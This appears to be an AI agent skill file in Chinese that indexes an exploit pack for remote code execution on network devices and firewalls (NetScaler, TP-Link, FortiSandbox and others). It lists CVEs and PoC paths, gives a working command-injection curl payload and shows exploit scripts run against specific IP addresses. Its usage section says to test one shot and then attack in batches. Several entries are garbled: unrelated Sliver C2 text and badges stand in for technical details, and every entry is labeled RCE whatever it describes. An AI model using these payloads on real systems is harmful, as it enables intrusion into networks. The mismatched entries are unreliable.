---
name: network-device-rce-pack-2026
aliases: ["网络设备命令执行怎么打", "防火墙有没有通用RCE", "设备面板能拿shell吗", "打网络设备囤了哪些招"]
description: "Use when 打网络设备/防火墙 RCE 补偿面。"
version: 1.0.0
tags: [network-device-rce-pack, cve, poc, 2026, cve-2026-3055, cve-2026-29781, cve-2026-3227, cve-2026-32941, cve-2026-39808, cve-2026-8451, cve-2026-8452, scanner, netscaler, memory, github, enterprise, link, router, command, linux, kernel, citrix, rce]
---

# 网络设备 RCE 补偿包

网络设备/防火墙/VPN 网关的远程代码执行。共 **7** 条，最高 CVSS 9.3。

> 每条给出：CVE / 真产品 / 机制 / 触发点 / PoC 绝对路径。目录名是历史批次桶，**不可信**。

| CVE | 产品/标题 | CVSS | 机制 |
|---|---|---|---|
| `CVE-2026-3055` | 🔍  Scanner   NetScaler Memory Overread Detection Tool | 9.3 | RCE |
| `CVE-2026-29781` | github enterprise | ? | RCE |
| `CVE-2026-3227` | TP Link Router OS Command Injection | ? | RCE |
| `CVE-2026-32941` | linux kernel | ? | RCE |
| `CVE-2026-39808` | (未抽出标题) | ? | RCE |
| `CVE-2026-8451` | Citrix NetScaler 内存过读（信息泄露） | ? | RCE |
| `CVE-2026-8452` | Citrix NetScaler 未授权堆溢出 → RCE（PreAuth RCE） | ? | RCE |

## 逐条明细

### CVE-2026-3055 — 🔍  Scanner   NetScaler Memory Overread Detection Tool

- CVSS: **9.3** ｜ 类型: `RCE` ｜ 落仓桶: `netscaler`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/netscaler/CVE-2026-3055`
- 机制: [![License: MIT](https://img.shields.io/badge/License-MIT-yellow.svg)](https://opensource.org/licenses/MIT) [![Python 3.8+](https://img.shields.io/badge/python-3.8+-blue.svg)](https://www.python.org/downloads/) [![CVSS](https://img.shields.io/badge/CVSS-9.3%20CRITICAL-red)](https://nvd.nist.gov/vuln/detail/CVE-2026-3055)

### CVE-2026-29781 — github enterprise

- CVSS: **?** ｜ 类型: `RCE` ｜ 落仓桶: `github-enterprise`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/github-enterprise/CVE-2026-29781`
- 机制: <p align="center"> <img src="https://github.com/user-attachments/assets/3571e711-9f66-42b4-9f2d-5793db3b31ac" alt="Sliver C2 Kill-Switch" width="200"> </p>

```
Expected Result & Proof of Crash: Upon receiving the malformed packet, the Sliver server triggers an immediate Nil-Pointer Dereference. Since the transport layer (mTLS/Yamux) fails to recover from this panic, the entire server process terminates with a SIGSEGV.

You can verify this by checking the server status:
```

### CVE-2026-3227 — TP Link Router OS Command Injection

- CVSS: **?** ｜ 类型: `RCE` ｜ 落仓桶: `tp-link`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/tp-link/CVE-2026-3227`
- 机制: ![CVE](https://img.shields.io/badge/CVE-2026--3227-red) ![Status](https://img.shields.io/badge/Status-Patched-success) ![Hardware](https://img.shields.io/badge/Target-TP--Link_Routers-blue) ![Language](https://img.shields.io/badge/Language-Python_|_C-yellow)

```
The `%s` format string is populated with an interface string (`X_TP_IfName`) parsed directly from the uploaded XML configuration. 

The execution flow:
1. **Upload**: `http_cgi_gdpr_main` -> `rdp_setObj` -> `rsl_setObj` -> `oal_pt_addPortTrigger`
2. **Parsing**: `oal_pt_addPortTrigger` calls `forward_parsePtOpenPort` to parse port lists.
3. **Execution**: The system builds the `iptables` command string and executes i
```

### CVE-2026-32941 — linux kernel

- CVSS: **?** ｜ 类型: `RCE` ｜ 落仓桶: `linux-kernel`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/linux-kernel/CVE-2026-32941`
- 机制: <p align="center"> <img src="https://github.com/user-attachments/assets/3571e711-9f66-42b4-9f2d-5793db3b31ac" alt="Sliver C2 Kill-Switch" width="200"> </p>

```
<p align="center">
  <img src="https://github.com/user-attachments/assets/3571e711-9f66-42b4-9f2d-5793db3b31ac" alt="Sliver C2 Kill-Switch" width="200">
</p>

---

A framework-wide vulnerability in Sliver C2 allows for an unauthenticated, remote Denial of Service by triggering Uncontrolled Memory Allocation (CWE-789 / CWE-400), leading to a process-wide Out-of-Memory (OOM) crash.

References: [Feedly](https://feedly.
```

### CVE-2026-39808 — (未抽出标题)

- CVSS: **?** ｜ 类型: `RCE` ｜ 落仓桶: `fortinet`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/fortinet/CVE-2026-39808`
- 机制: On November 2025, a critical vulnerability was discovered on Fortinet's FortiSandbox which allowed an unauthenticated attacker to execute commands in the underlying OS as root. The vulnerability was patched and finally made public on April 2026.

```
curl -s -k --get "http://$HOST/fortisandbox/job-detail/tracer-behavior" --data-urlencode "jid=|(id > /web/ng/out.txt)|"
```

### CVE-2026-8451 — Citrix NetScaler 内存过读（信息泄露）

- CVSS: **?** ｜ 类型: `RCE` ｜ 落仓桶: `citrix-netscaler`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/citrix-netscaler/CVE-2026-8451`
- 机制: - **英文名:** Citrix NetScaler memory overread - **产品:** Citrix NetScaler - **CWE:** CWE-125 越界读 - **CVSS:** 未标注（watchtowr / Aliz） - **受影响:** 见 Citrix CTX696604 - **修复版本:** 见 CTX696604 - **攻击向量:** 未授权请求 → 内核/进程内存过读 - **影响:** 信息泄露（可用于绕过 ASLR / 泄露指针，为 8452 RCE 铺路） - **前置条件:** 无（未授权）

```
python3 watchTowr-vs-Netscaler-CVE-2026-8451.py https://192.168.80.125
```

### CVE-2026-8452 — Citrix NetScaler 未授权堆溢出 → RCE（PreAuth RCE）

- CVSS: **?** ｜ 类型: `RCE` ｜ 落仓桶: `citrix-netscaler`
- PoC 目录: `/root/TGSEC-Qtzuu/domains/0day-exploits/citrix-netscaler/CVE-2026-8452`
- 机制: - **英文名:** Citrix NetScaler PreAuth heap overflow to RCE - **产品:** Citrix NetScaler ADC/Gateway - **CWE:** CWE-787 堆越界写 → RCE - **CVSS:** 未标注（watchtowr / Sina Kheirkhah） - **受影响:** NetScaler ADC/Gateway 14.1 < 14.1-72.61 · 13.1 < 13.1-63.18 - **修复版本:** 14.1-72.61+ / 13.1-63.18+ - **攻击向量:** 未授权请求触发 SAML 处理路径堆溢出 - **影响:** RCE（未授权，

```
python3 watchTowr-vs-Citrix-Netscaler-PreAuth-RCE.py --target https://172.16.5.12:9443/
```

## 用法

```bash
# 1) 确认目标产品与版本
# 2) 进对应 PoC 目录读 README/analysis 确认前置
# 3) 按上面的触发点/载荷打，先做单发验证再做批量
ls -la <上面对应的 PoC 目录>
```
